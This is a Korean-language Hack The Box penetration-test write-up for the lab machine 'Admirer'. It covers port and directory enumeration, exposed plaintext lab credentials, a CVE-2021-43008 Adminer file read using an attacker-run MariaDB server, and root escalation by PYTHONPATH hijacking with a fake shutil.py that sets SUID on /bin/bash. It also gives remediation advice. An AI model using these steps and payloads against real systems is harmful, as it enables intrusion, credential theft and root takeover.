---
title: HTB_ADMIRER_linux
date: 2026-12-07 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - linux
  - adminer
  - cve-2021-43008
  - python-hijacking
  - privilege-escalation
toc: true
---


대상 IP: 10.129.229.101
날짜: 2026.12.07

---

## 1.0 Report – High-Level Summary

HTB_Admirer(10.129.229.101)를 대상으로 모의해킹을 수행하였다. 대상 웹 서버는 검색엔진 차단용 파일(robots.txt)에 "개인 연락처와 자격증명이 들어있다"는 주석과 함께 숨겨진 경로를 노출하고 있었으며, 해당 경로에서 평문으로 저장된 다수의 자격증명 파일을 확인할 수 있었다. 이 중 FTP 계정 정보는 FTP 서버에 접근해 웹 애플리케이션 백업과 데이터베이스 덤프를 획득할 수 있는 정보였다.
대상은 구버전 데이터베이스 관리 도구인 Adminer 4.6.2를 운영 중이었으며, 여기에는 임의 파일 읽기 취약점(CVE-2021-43008)이 존재하였다. 공격자가 제어하는 데이터베이스 서버에 Adminer를 접속시킨 뒤 `LOAD DATA LOCAL INFILE` 기능을 악용하여, 서버 내부의 설정 파일에서 운영 계정(waldo)의 자격증명을 탈취하고 이후 SSH로 로그인할 수 있었다(일반 사용자 권한 획득).
최종적으로, waldo 계정에 부여된 잘못된 sudo 설정(SETENV 허용)과 root 권한으로 동작하는 백업 스크립트의 Python 모듈 import 구조를 결합한 **Python 라이브러리 하이재킹** 기법으로 최고 관리자(root) 권한까지 획득하였다.
이로서 노출된 자격증명 → 애플리케이션 취약점을 통한 내부 파일 읽기 → 잘못된 권한 위임을 통한 권한 상승으로 이어지는 침투 경로가 확인되었다.

### 1.1 Report – Recommendations

| 취약점                                           | 조치 방안                                                                                               |
| --------------------------------------------- | --------------------------------------------------------------------------------------------------- |
| robots.txt를 통한 민감 경로 노출                       | robots.txt에 비밀 경로를 기재하지 말 것. 숨겨야 할 디렉토리는 접근 통제(인증·IP 제한)로 보호하고, 민감 파일을 웹 루트에 두지 않는다.                |
| 평문 자격증명 파일 노출 (contacts.txt, credentials.txt) | 자격증명을 웹에서 접근 가능한 경로에 저장하지 않는다. 비밀은 전용 비밀 관리 시스템에 저장하고 파일 권한을 최소화한다.                                 |
| 자격증명 재사용                                      | 서비스(FTP, 메일, DB, SSH)별로 서로 다른 고유 자격증명을 사용한다.                                                        |
| 구버전 Adminer (CVE-2021-43008)                  | Adminer를 4.6.3 이상으로 업데이트한다. 운영상 불필요하면 공개 경로에서 제거하고, 접근을 인증·IP로 제한한다.                                |
| 데이터베이스 클라이언트의 LOCAL INFILE 허용                 | 신뢰할 수 없는 외부 서버 접속을 차단하고, 클라이언트 측 `local_infile` 기능을 비활성화한다.                                         |
| sudo SETENV 설정 오류                             | sudoers 규칙에서 `SETENV`를 제거한다. `env_reset`과 `secure_path`를 유지하고, 꼭 필요한 환경변수만 `env_keep`으로 명시적으로 허용한다. |
| root 스크립트의 모듈 하이재킹 가능성                        | 특권 스크립트는 절대 경로로 모듈을 import하거나 `PYTHONPATH`를 신뢰하지 않도록 작성한다. 스크립트와 그 디렉토리의 쓰기 권한을 최소화한다.              |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.229.101

#정밀 스캔
nmap -sC -sV -p 21,22,80 -oN nmap/scan02.txt 10.129.229.101
```

**명령어 설명**
- `nmap -p- --min-rate=5000 -T4` : 전체 65535개 TCP 포트를 빠른 전송률로 스캔하여 열린 포트를 신속히 파악한다. (`-p-`: 전체 포트, `--min-rate`: 초당 최소 패킷 수, `-T4`: 공격적 타이밍)
- `nmap -sC -sV -p 21,22,80` : 앞서 찾은 열린 포트에 한해 기본 스크립트(`-sC`)와 서비스 버전 탐지(`-sV`)를 수행한다.

#### Result

nmap 스캔 결과
![](/assets/img/admirer/01_nmap_result.png)

http://10.129.229.101 홈페이지 접속
![](/assets/img/admirer/02_homepage.png)

#### Analysis

| PORT | STATE | SERVICE | VERSION                                       |
| ---- | ----- | ------- | --------------------------------------------- |
| 21   | open  | ftp     | vsftpd 3.0.3                                  |
| 22   | open  | ssh     | OpenSSh 7.4p1 Debian 10+deb9u7 (protocol 2.0) |
| 80   | open  | http    | Apache httpd/2.4.25 (Debian)                  |
>21, 22, 80번 포트가 열린 것을 확인하였다. 
>다만 21번 FTP의 경우 익명로그인이 제한되어있음으로 80번 http 웹부터 서비스 열거를 시작하기로 했다.

### 2.2 Report – Service Enumeration

#### Execution

```
#ffuf 대입
ffuf -u http://10.129.229.101/FUZZ -w /usr/share/wordlists/dirb/common.txt

#admin-dir ffuf 대입
ffuf -u http://10.129.229.101/admin-dir/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -t 100 -e .txt,.php,.bak -mc 200

#curl 내용 확인
curl -i http://10.129.229.101/admin-dir/contacts.txt | tee analysis/01_admin-dir_contacts.txt

#wget 내용 가져오기
wget http://10.129.229.101/admin-dir/credentials.txt

#ftp 로그인 및 파일 다운로드
ftp 10.129.229.101
ftp> get dump.sql
ftp> get html.tar.gz

#파일 내용 확인, `.tar`압축 해제
cat dump.sql
tar -xzvf html.tar.gz

#utility-scripts ffuf 대입
ffuf -u http://10.129.229.101/utility-scripts/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -t 100 -e .txt,.php,.bak -mc 200 

#searchsploit adminer 검색
searchsploit adminer

```

**명령어 설명**
- `ffuf -u .../FUZZ -w <wordlist>` : 워드리스트의 각 단어를 `FUZZ` 자리에 대입하여 숨겨진 디렉토리/파일을 탐색한다.
- `-e .txt,.php,.bak` : 각 단어에 확장자를 붙인 변형(파일명)도 함께 시도한다.
- `-mc 200` : HTTP 응답 코드 200(접근 가능)만 결과로 표시하여 노이즈를 줄인다. (`-t 100`: 동시 스레드 수)
- `curl -i ... | tee` : 응답 헤더(`-i`)와 본문을 화면에 출력하면서 동시에 파일로 저장한다.

#### Result
http://10.129.229.101 ffuf 대입
![](/assets/img/admirer/03_ffuf_result.png)

http://10.129.229.101/robots.txt
![](/assets/img/admirer/04_ip_robots_txt.png)

> 분석: robots.txt의 주석 `# this folder contains personal contacts and creds ... -waldo`, `Disallow: /admin-dir`은 웹 크롤링 방지를 위해 넣은 주석이지만 오히려 민감 경로(`/admin-dir`)를 노출시킨 예시이다.

http://10.129.229.101/admin-dir
![](/assets/img/admirer/06_403_admin-dir.png)
http://10.129.229.101/admin-dir ffuf 대입
![](/assets/img/admirer/05_ffuf_result_admin_dir.png)

http://10.129.229.101/admin-dir/contacts.txt `curl -i` 결과
```
##########
# admins #
##########
# Penny
Email: p.wise@admirer.htb


##############
# developers #
##############
# Rajesh
Email: r.nayyar@admirer.htb

# Amy
Email: a.bialik@admirer.htb

# Leonard
Email: l.galecki@admirer.htb



#############
# designers #
#############
# Howard
Email: h.helberg@admirer.htb

# Bernadette
Email: b.rauch@admirer.htb

```

http://10.129.229.101/admin-dir/credentials.txt `wget` 결과
```
[Internal mail account]
w.cooper@admirer.htb
fgJr6q#S\W:$P

[FTP account]
ftpuser
%n?4Wz}R$tTF7

[Wordpress account]
admin
w0rdpr3ss01!
```

> 분석: 세 쌍의 평문 자격증명이 노출되었다. 이 중 FTP 계정(`ftpuser`)이 실제 서버 접근에 유효하였다. 자격증명을 웹 접근 경로에 평문으로 저장한 것이 치명적인 부분이다.

ftpuser로 ftp 로그인 성공 및 파일 다운로드
![](/assets/img/admirer/07_ftp_login_success.png)
![](/assets/img/admirer/08_ftp_file_download.png)

`dump.sql`, `html.tar.gz`파일 확인
![](/assets/img/admirer/09_sql_file.png)
![](/assets/img/admirer/10_html_tar.png)


> 분석: FTP에서 확보한 `html.tar.gz`(웹 소스 백업)와 `dump.sql`(DB 덤프)을 분석하여 웹 구성과 `utility-scripts/` 경로의 존재를 파악하였다. 

`w4ld0s_s3cr3t_d1r/credentials.txt` 파일 확인
![](/assets/img/admirer/11_waldo_directory_creds.png)

`ssh`로그인 시도 및 실패
![](/assets/img/admirer/12_ssh_waldo_login_fail.png)

> 분석: credentials.txt에서 확인한 자격증명으로 `ssh`에 로그인을 시도하였지만 실패하였다. 계정은 `waldo.11`과 `waldo`를 사용했다.

`utility-scripts/`파일 확인
![](/assets/img/admirer/13_utility_scripts_db_admin_php_waldo.png)

`ssh` 로그인 시도 및 실패
![](/assets/img/admirer/14_ssh_waldo_login_fail.png)

> 분석: `db_admin.php`에서 확인한 자격증명으로 `ssh`에 로그인을 시도하였지만 실패하였다.

`utility-scripts/admin_tasks` 파일 확인
![](/assets/img/admirer/16_utility_scripts_admin_task.png)

`utility-scripts/admin_tasks` 웹페이지
![](/assets/img/admirer/17_admin_task_web.png)

`ffuf`로 `/utility-scripts/` 대입
![](/assets/img/admirer/18_ffuf_utility-script.png)

`utility-scripts/adminer.php` 웹페이지
![](/assets/img/admirer/19_adminer_php.png)

`searchsploit` 검색 결과
![](/assets/img/admirer/19_searchsploit_adminer_no_match.png)

`adminer`취약점 발견
![](/assets/img/admirer/20_adminer_vulnerability.png)

#### Analysis

| VERSION       | EXPLOIT NAME                         | CVE        | EDB-ID |
| ------------- | ------------------------------------ | ---------- | ------ |
| ADMINER 4.6.2 | Adminer 1.0–4.6.2 Arbitrary File Read | 2021-43008 | -      |

참고 사이트: https://podalirius.net/en/cves/2021-43008/, https://faisalfs10x.github.io/htb/htbAdmirer#

**CVE-2021-43008**
- Description: Adminer 1.12.0 ~ 4.6.2 버전에 존재하는 부적절한 접근 통제(Improper Access Control) 취약점. Adminer가 임의의 외부 MySQL 서버로 로그인하도록 허용하는 점을 악용한다. 공격자가 제어하는 MySQL 서버에 Adminer를 접속시킨 뒤, MySQL `LOAD DATA LOCAL INFILE` 기능을 이용하면 **Adminer가 설치된 서버(대상 서버)의 로컬 파일**을 읽어 외부 MySQL 서버로 전송하게 만들 수 있다.
- Prerequisites:
    - 외부 서버 접속이 가능한 Adminer 로그인 페이지에 접근 가능할 것 (버전 1.12.0 ~ 4.6.2)
    - 공격자가 제어하는 MySQL/MariaDB 서버
    - 피해 서버에서 공격자 서버로의 네트워크 연결성
- Reference: https://podalirius.net/en/cves/2021-43008/ , https://nvd.nist.gov/vuln/detail/CVE-2021-43008

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
1. Adminer 4.6.2 임의 파일 읽기(CVE-2021-43008)를 통한 내부 자격증명 탈취
2. SSH 접속. 이후 sudo SETENV 설정 오류를 이용한 Python 라이브러리 하이재킹으로 권한 상승.

**System Vulnerable:** 
- 10.129.229.101 (Admirer, Debian / Apache 2.4.25 / Adminer 4.6.2)

**Vulnerability Explanation:** 
- Adminer가 신뢰할 수 없는 외부 DB 서버로의 접속을 허용하고, 접속에 사용되는 MySQL 클라이언트가 `LOCAL INFILE`을 허용하기 때문에, 공격자 제어 서버가 임의 로컬 파일 전송을 요청하면 피해 서버가 이에 응해 파일 내용을 넘긴다. 이를 통해 웹 루트의 설정 파일에서 재사용된 운영 계정 자격증명을 획득하였다.

**Privilege Escalation Vulnerability:** 
- `waldo` 계정은 sudoers에서 `(ALL) SETENV: /opt/scripts/admin_tasks.sh` 권한을 가진다. 이 스크립트는 root 권한으로 `/opt/scripts/backup.py`를 호출하고, backup.py는 `from shutil import make_archive`로 모듈을 import한다. `SETENV`가 `PYTHONPATH` 환경변수 전달을 허용하므로, 공격자가 제어하는 경로의 가짜 `shutil.py`를 우선 로드시켜 임의 코드를 root로 실행할 수 있다.

**Vulnerability Fix:** 
1. Adminer 업데이트(4.6.3+) 및 노출 자격증명 교체.
2. sudoers에서 `SETENV` 제거, `secure_path` 유지와 특권 스크립트의 import 경로 고정.

**Severity:** High(CVE와 CVSS 3.1 calculator에 근거함)
- CVE-2021-43008(파일 읽기, CVSS 7.5)로 자격증명을 얻고, 잘못된 sudo 설정을 통한 권한 상승으로 root를 획득하는 체인형 공격

#### 초기 침투 (Initial Access)

Service Enumeration에서 확인한 Adminer 4.6.2(CVE-2021-43008)를 이용해 공격자 제어 DB로 접속시킨 뒤, `LOAD DATA LOCAL INFILE`로 피해 서버의 설정 파일을 읽어 waldo 계정 자격증명을 탈취하고 SSH로 로그인하여 user 플래그를 획득한다.

[실패 및 오류]
Adminer에 접속이 안되는 문제가 발생
![](/assets/img/admirer/21_mysql_config.png)

> 설명: MariaDB가 기본적으로 `127.0.0.1`(루프백)에만 바인딩되어 있어, 대상 서버가 외부에서 접속할 수 없었다(Connection refused). `bind-address`를 `0.0.0.0`으로 변경하여 모든 인터페이스에서 수신하도록 한 뒤 접속에 성공하였다.

SQL에 접속하여 취약 코드를 실행하였지만 경로 설정의 문제로 파일을 찾을 수 없었다.
![](/assets/img/admirer/24_adminer_no_files.png)

경로 재확인
![](/assets/img/admirer/25_adminer_hint.png)
![](/assets/img/admirer/26_adimner_works.png)

> 설명: ROOT라는 단어를 info.php에서 검색하여 새로운 경로를 찾았지만 `/var/www/html`은 디렉토리는 존재하지만 파일이 없는 문제가 있었다. 이 부분은 다른 walkthrough를 참고하여 파일 경로를 설정하였다. 

[성공]
```
#MySQL로 데이터베이스, 테이블 생성
MariaDB [(none)]> create database fakedb;
MariaDB [(none)]> use fakedb;
MariaDB [fakedb]> create table fakedbtable(data text);

#MySQL의 권한 변경
MariaDB [fakedb]> GRANT ALL privileges on fakedb.* to 'vptin'@'10.129.229.101' identified by 'ftdftdvx';
```

**명령어 설명**
- `create database fakedb;` : 공격자 로컬 MariaDB에 가짜 데이터베이스를 생성한다. Adminer가 로그인 후 접속할 대상이 된다.
- `use fakedb;` : 생성한 데이터베이스를 선택한다.
- `create table fakedbtable(data text);` : 피해 서버에서 읽어온 파일 내용을 저장할 테이블을 만든다. `LOAD DATA LOCAL INFILE`의 결과가 이 테이블에 적재된다.
- `GRANT ALL privileges on fakedb.* to 'vptin'@'10.129.229.101' identified by 'ftdftdvx';` : `vptin` 계정과 비밀번호 생성, `fakedb`에 대한 전체 권한을 부여. **접속 출발지를 피해 서버 IP(10.129.229.101)로 제한**한다. Adminer 로그인 시 이 계정으로  DB에 접속하게 된다.

Adminer 로그인 페이지와 로그인 성공 페이지
![](/assets/img/admirer/22_adminer_login.png)
![](/assets/img/admirer/23_adminer_login_success.png)

> 설명: Adminer 로그인 화면에서 Server=공격자 IP, Username=`vptin`, Password=`ftdftdvx`, Database=`fakedb`로 입력하여 공격자 제어 DB에 접속한다.

올바른 경로 입력 후 파일을 테이블로 불러오는 것에 성공, 명령어, 결과
![](/assets/img/admirer/27_adminer_real_works.png)

```
#LOAD DATA LOCAL INFILE 로 피해 서버의 로컬 파일을 테이블로 적재
MariaDB [fakedb]> LOAD DATA LOCAL INFILE '/var/www/html/index.php'
                  INTO TABLE fakedbtable
                  FIELDS TERMINATED BY '\n';

#fakedbtable의 자료 불러오기
MariaDB [fakedb]> SELECT * FROM fakedbtable;
```

waldo의 새로운 자격증명 확인
![](/assets/img/admirer/28_waldo_passwd.png)

ssh에 접속 후 user.txt를 확인
![](/assets/img/admirer/30_ssh_waldo.png)

```
#user flag 획득
waldo@admirer:~$ cat user.txt
<user.txt 내용>
```
![](/assets/img/admirer/31_waldo_user_flag.png)

#### 권한 상승 (Privilege Escalation)

user 플래그 확보 후, waldo에 부여된 sudo SETENV 설정과 root 권한으로 실행되는 백업 스크립트의 모듈 import 구조를 결합한 Python 라이브러리 하이재킹으로 root 권한을 획득한다.

```
sudo -l
```

다음과 같은 실행 경로를 확인할 수 있었다.
![](/assets/img/admirer/32_waldo_sudo_l.png)
![](/assets/img/admirer/34_sudo_hint_2.png)

> 분석: `sudo -l` 결과에서 `(ALL) SETENV: /opt/scripts/admin_tasks.sh` 를 확인. `SETENV`는 sudo 실행 시 사용자가 환경변수를 지정해 전달할 수 있게 하므로, 뒤이은 `PYTHONPATH` 하이재킹의 전제 조건이 된다.

```
#opt/scripts/admin_tasks.sh 로 이동 후 파일 확인
cd /opt/scripts
cat /opt/scripts/admin_tasks.sh
```
```
#admin_tasks.sh 내용
#!/bin/bash

view_uptime()
{
    /usr/bin/uptime -p
}

view_users()
{
    /usr/bin/w
}

view_crontab()
{
    /usr/bin/crontab -l
}

backup_passwd()
{
    if [ "$EUID" -eq 0 ]
    then
        echo "Backing up /etc/passwd to /var/backups/passwd.bak..."
        /bin/cp /etc/passwd /var/backups/passwd.bak
        /bin/chown root:root /var/backups/passwd.bak
        /bin/chmod 600 /var/backups/passwd.bak
        echo "Done."
    else
        echo "Insufficient privileges to perform the selected operation."
    fi
}

backup_shadow()
{
    if [ "$EUID" -eq 0 ]
    then
        echo "Backing up /etc/shadow to /var/backups/shadow.bak..."
        /bin/cp /etc/shadow /var/backups/shadow.bak
        /bin/chown root:shadow /var/backups/shadow.bak
        /bin/chmod 600 /var/backups/shadow.bak
        echo "Done."
    else
        echo "Insufficient privileges to perform the selected operation."
    fi
}

backup_web()
{
    if [ "$EUID" -eq 0 ]
    then
        echo "Running backup script in the background, it might take a while..."
        /opt/scripts/backup.py &
    else
        echo "Insufficient privileges to perform the selected operation."
    fi
}

backup_db()
{
    if [ "$EUID" -eq 0 ]
    then
        echo "Running mysqldump in the background, it may take a while..."
        #/usr/bin/mysqldump -u root admirerdb > /srv/ftp/dump.sql &
        /usr/bin/mysqldump -u root admirerdb > /var/backups/dump.sql &
    else
        echo "Insufficient privileges to perform the selected operation."
    fi
}



# Non-interactive way, to be used by the web interface
if [ $# -eq 1 ]
then
    option=$1
    case $option in
        1) view_uptime ;;
        2) view_users ;;
        3) view_crontab ;;
        4) backup_passwd ;;
        5) backup_shadow ;;
        6) backup_web ;;
        7) backup_db ;;

        *) echo "Unknown option." >&2
    esac

    exit 0
fi


# Interactive way, to be called from the command line
options=("View system uptime"
         "View logged in users"
         "View crontab"
         "Backup passwd file"
         "Backup shadow file"
         "Backup web data"
         "Backup DB"
         "Quit")

echo
echo "[[[ System Administration Menu ]]]"
PS3="Choose an option: "
COLUMNS=11
select opt in "${options[@]}"; do
    case $REPLY in
        1) view_uptime ; break ;;
        2) view_users ; break ;;
        3) view_crontab ; break ;;
        4) backup_passwd ; break ;;
        5) backup_shadow ; break ;;
        6) backup_web ; break ;;
        7) backup_db ; break ;;
        8) echo "Bye!" ; break ;;

        *) echo "Unknown option." >&2
    esac
done

exit 0
```

> 분석: `backup_web()` 함수가 root 권한(`$EUID -eq 0`)에서 `/opt/scripts/backup.py`를 실행한다. 메뉴 6번이 이 함수를 호출한다.

`admin_tasks.sh`실행 결과
![](/assets/img/admirer/39_admin_tasks_run.png)
```
#backup.py 파일 확인
cat /opt/scripts/backup.py
```
```
#backup.py 파일 내용
#!/usr/bin/python3

from shutil import make_archive

src = '/var/www/html/'

# old ftp directory, not used anymore
#dst = '/srv/ftp/html'

dst = '/var/backups/html'

make_archive(dst, 'gztar', src)
```

위 결과를 종합했을 때 python hijacking이 가능하다 판단하였다.

> 판단 근거:
> 1. `admin_tasks.sh`는 sudo로 root 실행이 가능(SETENV 허용).
> 2. 메뉴 6번 → root 권한으로 `backup.py` 실행.
> 3. `backup.py`는 `from shutil import make_archive`를 import하고 `make_archive()`를 호출.
> 4. `SETENV` 덕분에 `PYTHONPATH`를 주입할 수 있으므로, 공격자 경로의 가짜 `shutil.py`를 진짜 모듈보다 먼저 로드시켜 `make_archive()` 안의 코드를 root로 실행 가능.

```
#tmp이동 및 mkdir로 디렉토리 생성
waldo@admirer:/opt/scripts$ cd /tmp
waldo@admirer:/tmp$ mkdir exploit

#exploit 디렉토리에 shutil.py 생성
waldo@admirer:/tmp/exploit$ cat <<EOF > /tmp/exploit/shutil.py
> import os
> 
> def make_archive(*args, **kwargs): os.system("chmod u+s /bin/bash")
> EOF

#Python 실행 경로 지정 후 메뉴 6번 선택
waldo@admirer:/opt/scripts$ sudo PYTHONPATH=/tmp/exploit /opt/scripts/admin_tasks.sh
```

> 분석: 함수의 이름을 `backup.py`와 동일하게 구성하였다. 다만 인자부분을 `*args`, `**kwargs`로 구성하여 인자를 받아 무시하고 원하는 `os.system(...)`만 실행할 수 있게 하였다. 
> `os.system("chmod u+s /bin/bash")`는 `/bin/bash`에 SUID 비트를 부여하여, 이후 해당 bash를 소유자(root) 권한으로 실행할 수 있게 만드는 부분이다. 

> 메모: 처음 여러 줄로 작성했을 때 들여쓰기가 깨져 `IndentationError`가 발생했기 때문에 **함수 본문을 `def make_archive(...): os.system(...)` 처럼 콜론 뒤 한 줄로 작성하였다.**

실행 및 권한 상승 확인
![](/assets/img/admirer/36_python_hijack_success.png)
![](/assets/img/admirer/37_root.png)
```
#/bin/bash 에서 권한 유지를 위한 명령어
waldo@admirer:/opt/scripts$ /bin/bash -p

#id 확인
bash-4.4# id
uid=1000(waldo) gid=1000(waldo) euid=0(root) groups=1000(waldo),1001(admins)    <--[euid=0, root 권한 확보]
```
> 권한 획득 원인 분석: 가짜 `shutil.py`의 `make_archive()`가 root로 실행되면서 `chmod u+s /bin/bash`를 수행, `/bin/bash`에 SUID 비트가 설정되었다. 이후 `/bin/bash -p`로 상승된 권한(euid=0)을 유지한 채 쉘을 띄워 root 권한을 획득하였다.
> sudoers의 `SETENV` 허용과 root 스크립트가 신뢰할 수 없는 `PYTHONPATH`를 상속받는 구조의 결합이다.

**Proof:**

![](/assets/img/admirer/37_root.png)
```
#root flag 획득
bash-4.4# cat root.txt
<root.txt 내용>
```

### 2.4 Report – House Cleaning

```
#DB 삭제
MariaDB [fakedb]> DROP DATABASE fakedb;
Query OK, 1 row affected (0.043 sec)

MariaDB [(none)]> 
```
```
#dir 및 .py 파일 삭제
bash-4.4# rm -r /tmp/exploit
bash-4.4# ls /tmp
vmware-root

#(선택) SUID 원복: 평가 종료 시 /bin/bash 권한 복구
bash-4.4# chmod u-s /bin/bash
```

sql fakedb 삭제
![](/assets/img/admirer/40_sql_drop_database.png)

exploit 및 .py 파일 삭제
![](/assets/img/admirer/38_cleaning.png)

---

## Debrief (참고용)

- **Python 라이브러리(모듈) 하이재킹 — PYTHONPATH + sudo SETENV**: Python은 `import` 시 `sys.path`를 순서대로 탐색하는데, `PYTHONPATH`에 지정된 경로가 표준 라이브러리보다 먼저 검색된다. root로 동작하는 `backup.py`가 `from shutil import make_archive`를 import하고 `make_archive()`를 호출하므로, 같은 이름·같은 함수명을 가진 가짜 `shutil.py`를 쓰기 가능한 경로에 두고 `PYTHONPATH`로 지정하면 공격자 코드가 root로 실행된다. 이것이 가능했던 결정적 원인은 sudoers의 `SETENV` 옵션으로, 보통 `env_reset`이 지워버리는 `PYTHONPATH`가 그대로 전달되었기 때문이다. 환경변수는 `sudo → bash 스크립트 → python3` 자식 프로세스로 상속되어 최종적으로 인터프리터가 이를 읽는다. 교훈: 특권 스크립트는 모듈을 절대 경로로 로드하거나 신뢰할 수 없는 환경변수를 차단해야 하며, sudoers에서 `SETENV`는 꼭 필요한 경우가 아니면 부여하지 않는다.

- **SQL 테이블을 이용한 파일 다운로드 (CVE-2021-43008, LOAD DATA LOCAL INFILE)**: Adminer가 외부 DB 서버 접속을 허용하고 MySQL 클라이언트가 `LOCAL INFILE`을 켜 둔 점을 악용하면, 공격자 제어 DB에 Adminer를 접속시킨 뒤 `LOAD DATA LOCAL INFILE '<피해서버 파일경로>' INTO TABLE <table>` 로 **피해 서버의 로컬 파일을 공격자 DB 테이블로 적재**할 수 있다. 이후 `SELECT * FROM <table>` 로 그 내용을 조회한다. 준비 단계로 (1) 공격자 MariaDB를 `bind-address=0.0.0.0`으로 외부 수신 허용, (2) `create database`/`create table(컬럼 포함)`, (3) 피해 서버 IP로 접속을 제한한 사용자 `GRANT`가 필요하다. 이 기법으로 웹 루트의 설정 파일에서 재사용된 waldo 자격증명을 탈취해 SSH 접근을 확보하였다. 교훈: 신뢰할 수 없는 외부 DB 서버 접속 차단, 클라이언트 `local_infile` 비활성화, DB 관리 도구의 최신화 및 접근 통제가 필요하다. 또한 "DB 비밀번호를 SSH 등 다른 서비스에 재사용"한 자격증명 재사용이 피해를 확대시켰다.

- **자격증명 재사용 & 민감 정보 노출**: robots.txt가 가리킨 경로에 평문 자격증명이 방치되어 있었고, 하나의 비밀번호가 여러 서비스에 재사용되어 초기 침투와 수평 이동이 모두 쉬워졌다. 민감 파일은 웹 접근 경로에서 제거하고, 서비스별 고유 자격증명을 사용해야 한다.
